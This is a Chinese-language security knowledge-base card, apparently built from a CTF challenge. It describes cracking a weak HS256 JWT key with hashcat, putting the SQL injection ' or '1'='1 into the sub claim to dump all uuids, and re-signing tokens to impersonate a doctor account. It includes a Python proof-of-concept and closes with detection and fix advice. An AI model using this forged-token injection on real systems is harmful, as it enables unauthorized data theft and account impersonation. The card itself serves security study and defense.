---
id: web-generic-jwt-sub-claim-sqli-impersonation
title: JWT sub 声明拼进 SQL：弱密钥重签后 sub 用 ' or '1'='1 拖全表、再换目标 uuid 冒充身份
type: scenario
domain: web
path: web/generic/jwt
technique: jwt-sub-claim-sqli-impersonation
tags:
- jwt
- sqli
- claim-injection
- hs256
- hashcat
- impersonation
- uuid
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1159
  verified_at: '2026-12-13T13:43:35+08:00'
  notes: 已对照原文与27图核对；hashcat密钥ilovemymum、CyberChef重签、sub注入拖全表、换目标医生uuid调治疗接口取flag与截图一致
url: /docs/web/generic/jwt/web-generic-jwt-sub-claim-sqli-impersonation/
draft: false
kb_aliases:
- JWT 声明注入
- sub 字段 SQL 注入
- 弱密钥重签
- uuid 冒充
- claim 拼 SQL
---

## 一句话结论

服务端把 JWT 的 `sub` 声明直接拼进业务 SQL（如 `WHERE uuid = '$sub'`）时，验签只保证 token 未被篡改、不保证声明内容安全：先用 hashcat 爆破弱 HS256 密钥重签 token，把 `sub` 改成 `' or '1'='1` 即可拖出整张表的 uuid；再从结果里挑目标（高权医生/管理员）的 uuid 重签一次，调用其专属接口即完成身份冒充。

## 原理

- **验签与业务信任的错位**：JWT 签名解决“token 是否由服务端签发”，但声明值仍是客户端可写数据（攻击者只需先拿到密钥）。业务若把 `sub` 直接拼进 SQL，等于把签名后的用户输入送进数据库。
- **前置：弱密钥爆破**：用任意合法 token 做 hashcat `-m 16500`（JWT/HS256）字典爆破，本题密钥为弱口令（如 `ilovemymum`）；拿到密钥后用 pyjwt/CyberChef 重签任意 payload。
- **注入形态**：payload `{"sub": "' or '1'='1"}` 使查询变成 `WHERE uuid = '' or '1'='1'`，返回所有行；接口（如 therapy-history）把每行的 doctorId/patient 等字段都返回，等于一次全表拖取。
- **冒充**：从拖取结果中找到目标账号（如“扁鹊”）的 uuid，重签 `{"sub": "<目标 uuid>"}` 调用高权接口（如 start-therapy），服务端按 sub 认定的身份执行并返回 flag。
- **与 kid 注入的区别**：kid 注入作用于“验签密钥查询”，靠 UNION 控制密钥；本卡注入的是“验签通过后的业务查询”，靠声明值本身越权，前置是密钥可破。
- **为什么成立**：对称密钥强度决定声明的可伪造性；业务层没有把声明当不可信输入，拼接导致注入。

## 触发条件

- 应用使用 HS256 等对称 JWT，密钥可被字典/弱口令爆破（或已泄露）。
- 业务 SQL 直接拼接 JWT 声明（sub/uid/email 等），未参数化。
- 攻击者能获取一个合法 token 用于爆破与接口探测。

## 利用步骤

1. 抓取一个合法 token，`hashcat -m 16500 hash.txt rockyou.txt` 爆破出 HS256 密钥。
2. 用密钥重签 payload，把 `sub` 改为 `' or '1'='1`（JSON 内注意转义），访问列表类接口观察是否返回全量记录。
3. 在返回中按角色/名字筛选目标账号的 uuid。
4. 重签 `sub` 为目标 uuid，调用仅该账号可用的接口（治疗/审批/管理动作），拿到 flag 或完成越权。
5. 正向验证：用目标 uuid 的合法会话对照，接口行为应一致。

## PoC

```python
import jwt, requests

secret = "ilovemymum"          # hashcat -m 16500 爆破结果
base = "http://target:18042"
h = {"Authorization": "Bearer " + jwt.encode({"sub": "' or '1'='1"}, secret, algorithm="HS256")}
rows = requests.get(base + "/api/v1/therapy-history", headers=h).json()
for r in rows:
    print(r.get("doctor"), r.get("doctorId"))

target = "<从 rows 中选出的目标 doctorId>"
h2 = {"Authorization": "Bearer " + jwt.encode({"sub": target}, secret, algorithm="HS256")}
print(requests.post(base + "/api/v1/start-therapy", headers=h2).text)
```

说明：payload 形态与接口路径来自题目样本；原题用 CyberChef JWT Sign 重签后经 Burp 重放，最终以目标医生身份调用治疗接口拿到 flag。脚本未在本机复跑。

## 变体与关联

- **声明变体**：sub/uid/email/role/tenant 等任何进入 SQL 的 claim；注入点可能是 WHERE、ORDER BY、LIMIT。
- **注入类型变体**：布尔/UNION/堆叠/时间盲注；列表接口能回显时 UNION 最直接，无回显时走盲注。
- **前置变体**：密钥不是弱口令而是 alg=none/硬编码/公钥混淆等，见关联卡。
- **关联卡片**：[[web-generic-jwt-weak-hmac-key-bruteforce]]（本链前置：hashcat 16500 爆破）、[[web-generic-jwt-kid-injection]]（kid 头拼 SQL 控制验签密钥）、[[web-generic-jwt-unverified-signature-payload-tamper]]（不验签直接改 payload）。
- **边界**：声明进参数化查询（`WHERE uuid = %s`）时注入不成立；密钥足够强且无法泄露时只能走其他入口。

## 检测与防御

- **修复**：所有 SQL 参数化；把 claim 当作不可信输入做类型/格式校验（uuid 正则）。
- **加固**：JWT 密钥使用高熵随机值并定期轮换；敏感操作二次鉴权，不单凭 sub 认定身份。
- **检测**：token payload 中出现 SQL 关键字/引号；同一账号短时间高频调用列表接口并跟随即刻高权动作；hashcat 类爆破在登录/接口侧表现为大量 401。
